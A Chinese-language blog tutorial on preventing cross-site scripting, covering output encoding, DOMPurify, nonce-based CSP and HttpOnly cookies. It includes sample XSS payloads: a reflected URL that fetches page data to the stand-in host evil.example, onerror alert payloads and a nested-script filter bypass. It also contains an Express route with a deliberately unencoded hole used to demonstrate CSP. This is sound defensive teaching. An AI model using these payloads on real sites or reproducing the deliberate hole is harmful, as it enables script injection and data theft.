---
title: XSS Cross Site Scripting
date: 2021-09-08
updated: 2026-12-26
topic: 其他
tags:
  - security
summary: XSS 是讓別人的字串在你的網站上被當成程式執行。這篇分清楚三種類型，實際比較 textContent、innerHTML、輸出編碼、DOMPurify 和 CSP 的差別。
keyPoints:
  - "XSS 是攻擊者的輸入在你的網站上被當成 HTML 或 JavaScript 執行。"
  - "防 XSS 的主力是依照輸出的位置做編碼，前端框架預設會幫你做這件事。"
  - "Content-Security-Policy 是第二道防線，漏掉某個輸出點時還能擋住腳本執行。"
faq:
  - q: "把 script 標籤過濾掉就能防 XSS 嗎？"
    a: "不能，攻擊可以寫在圖片的事件屬性、javascript: 網址等很多地方，黑名單永遠列不完。"
  - q: "用 React 就不會有 XSS 嗎？"
    a: "不是，React 會編碼放進 JSX 的文字，但 dangerouslySetInnerHTML 和使用者提供的網址仍然要自己把關。"
  - q: "HttpOnly cookie 可以防 XSS 嗎？"
    a: "HttpOnly 只能讓腳本讀不到那個 cookie，擋不住攻擊者的腳本用你的身分發請求。"
legacyPath: /blogs/other/2021/20210908_1.html
---

前端最需要知道的資安問題大概就是 XSS（Cross Site Scripting）。這道防線一破，[CSRF] 那些保護也跟著失效。

XSS 是攻擊者的輸入在你的網站上被當成 HTML 或 JavaScript 執行。一旦執行起來，它跟你自己寫的程式是同一個來源，同源政策不會擋它：讀得到畫面上的資料，也能用使用者的身分打 API。

## 三種類型

**Reflected（反射型）**：惡意內容放在網址參數裡，伺服器原封不動塞回頁面。

```text
https://shop.example/search?q=<img src=x onerror="fetch('https://evil.example/?d='+document.title)">
```

看到網址前面是平常逛的網站，就不疑有他點下去了。實務上網址還會再編碼或藏在短網址裡，根本看不出來。

**Stored（儲存型）**：惡意內容存進資料庫，例如留言板。之後每個打開那頁的人都中招，直到資料被刪掉為止。

**DOM-based**：問題完全在前端，JavaScript 把網址或其他輸入寫進危險的地方，伺服器可能根本沒看到那段內容。

## 哪些寫法危險

```javascript
const name = '<img src=x onerror="alert(1)">'

el.textContent = name // 安全：原樣顯示成文字
el.innerHTML = name // 危險：圖片載入失敗，onerror 就執行了
```

順帶一提，用 `innerHTML` 塞 `<script>` 標籤是不會執行的。在 Chrome 試，確實沒反應，但換成上面的 `<img onerror>` 就跳出來了，所以「沒有 script 就安全」完全不成立。

要小心的地方：

- 解析 HTML：`innerHTML`、`outerHTML`、`insertAdjacentHTML`、`document.write`
- 把字串當程式：`eval`、`new Function`、傳字串給 `setTimeout` / `setInterval`
- 網址：使用者提供的 `href`、`src`，要擋掉 `javascript:`

## 不好的防禦：自己過濾字串

過濾掉 `<script>` 就好了吧？如果是這樣想，駭客想得比你更深，因為你只在第二層。

```text
<scr<script>ipt>alert(1)</scr</script>ipt>
```

把裡面的 `<script>` 和 `</script>` 刪掉之後，剛好拼回一組完整的標籤。更別說事件屬性、各種編碼，甚至有人能只用 `[]()!+` 這幾個字元寫出整段程式。黑名單是列不完的。

## 正確的做法一：依輸出位置編碼

資料顯示成文字時，把有特殊意義的字元換掉：

```javascript
function escapeHtml(value) {
  return String(value).replace(
    /[&<>"']/g,
    (char) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[char],
  )
}
```

同一段輸入，直接串進 HTML 會執行，經過 `escapeHtml` 就只是畫面上的一串字。

這個函式只適用在**元素內容**和**加了引號的屬性值**。放進網址參數要用 `encodeURIComponent`，放進 `<script>` 或 `style` 裡又是另一套規則，最好的辦法是根本不要把使用者資料放到那兩個地方。

防 XSS 的主力是依照輸出的位置做編碼，前端框架預設會幫你做這件事。React 的 JSX、Vue 的 `{{ }}` 都是。缺口通常出在你主動繞過它的時候：`dangerouslySetInnerHTML`、`v-html`。

## 正確的做法二：真的要顯示 HTML 就做清理

富文本編輯器的內容沒辦法整個編碼掉，這時用 [DOMPurify] 這類維護中的函式庫：

```javascript
import DOMPurify from 'dompurify'

DOMPurify.sanitize('<b>哈囉</b><img src=x onerror="alert(1)"><a href="javascript:alert(1)">點我</a>')
// <b>哈囉</b><img src="x"><a>點我</a>
```

`onerror` 和 `javascript:` 網址被拿掉，正常的標籤留著。套件要記得更新，清理工具也會被找到繞過的方法。

## 第二道防線：Content-Security-Policy

Content-Security-Policy 是第二道防線，漏掉某個輸出點時還能擋住腳本執行。用 nonce 的寫法是每次回應產生一個亂數，只有帶著它的 `<script>` 能跑：

```javascript
import { randomBytes } from 'node:crypto'

app.get('/search', (req, res) => {
  const nonce = randomBytes(16).toString('base64')
  res.setHeader(
    'Content-Security-Policy',
    `script-src 'nonce-${nonce}'; object-src 'none'; base-uri 'none'`,
  )
  // 故意留下沒編碼的漏洞
  res.send(`<p>${req.query.q}</p><script nonce="${nonce}">document.title = 'ok'</script>`)
})
```

帶著 `<img onerror>` 去打這個路由，Chrome 主控台會說違反 CSP、不執行，自己帶 nonce 的腳本照常跑。nonce 一定要每次不同，寫死就等於沒設。更多指令在[用 Header 讓網站更安全]。

還可以再加 [Trusted Types]（`require-trusted-types-for 'script'`），讓瀏覽器直接拒絕把一般字串塞進 `innerHTML` 這類地方。瀏覽器支援度要先查。

## Cookie 要設 HttpOnly

```text
Set-Cookie: sid=abc123; Secure; HttpOnly; SameSite=Lax; Path=/
```

設了 `HttpOnly` 的 cookie 不會出現在 `document.cookie` 裡。但 HttpOnly 只能讓腳本讀不到那個 cookie，擋不住攻擊者的腳本用你的身分發請求。所以它是降低損失，不是防禦。

## 那個 X-XSS-Protection 呢

我原本建議設 `X-XSS-Protection: 1; mode=block`，現在不要了。主流瀏覽器已經沒有這個過濾器，它在舊瀏覽器上甚至可能製造出新的漏洞。要嘛不設，要嘛明確設 `0`。

其他情境的細節看 [OWASP 的 XSS 防護指南]。

---
訂正：舊版建議啟用 X-XSS-Protection，現在不應啟用；HTML entity 少了分號，示範用的 script 與 innerHTML 拼錯。

[CSRF]: /articles/csrf
[用 Header 讓網站更安全]: /articles/security-headers
[DOMPurify]: https://github.com/cure53/DOMPurify
[Trusted Types]: https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API
[OWASP 的 XSS 防護指南]: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
